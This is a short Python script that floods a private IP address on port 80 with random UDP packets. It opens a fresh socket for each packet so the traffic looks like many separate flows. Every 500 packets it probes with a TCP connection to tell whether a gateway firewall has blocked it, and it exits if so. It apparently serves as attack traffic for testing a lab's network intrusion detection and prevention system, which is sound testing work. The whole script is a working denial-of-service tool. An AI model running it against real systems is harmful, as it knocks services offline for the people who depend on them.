import socket
import random
import time
import sys

# --- CONFIGURATION ---
TARGET_IP = "192.168.137.117"  # Matches your NIDS Target
TARGET_PORT = 80

print(f"--- STARTING MULTI-FLOW FLOOD ATTACK ON {TARGET_IP} ---")
print("Press Ctrl+C to stop...")

packet_count = 0

try:
    while True:
        # 1. New Socket = New Source Port = New Flow
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        payload = random._urandom(1024)
        sock.sendto(payload, (TARGET_IP, TARGET_PORT))
        sock.close()
        
        packet_count += 1
        if packet_count % 100 == 0:
            print(f"[+] Sent {packet_count} malicious flows...", end="\r")
            
        # [NEW] The "Self-Aware" Firewall Check
        # Every 500 packets, try a quiet TCP connection to see if we've been blocked
        if packet_count % 500 == 0:
            try:
                check_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                check_sock.settimeout(0.5) # Very fast timeout
                check_sock.connect((TARGET_IP, TARGET_PORT))
                check_sock.close()
            except (socket.timeout, ConnectionError, OSError):
                print("\n\n[-] ERROR: Network Unreachable (Timeout).")
                print("[-] FATAL: The Gateway NIPS Firewall has blacklisted our IP!")
                print(f"[-] Attack neutralized at {packet_count} packets. Shutting down...")
                sys.exit(0) # Visually kills the script
            
        # 4. SAFETY DELAY
        time.sleep(0.001) 

except KeyboardInterrupt:
    print(f"\nAttack Stopped. Total packets: {packet_count}")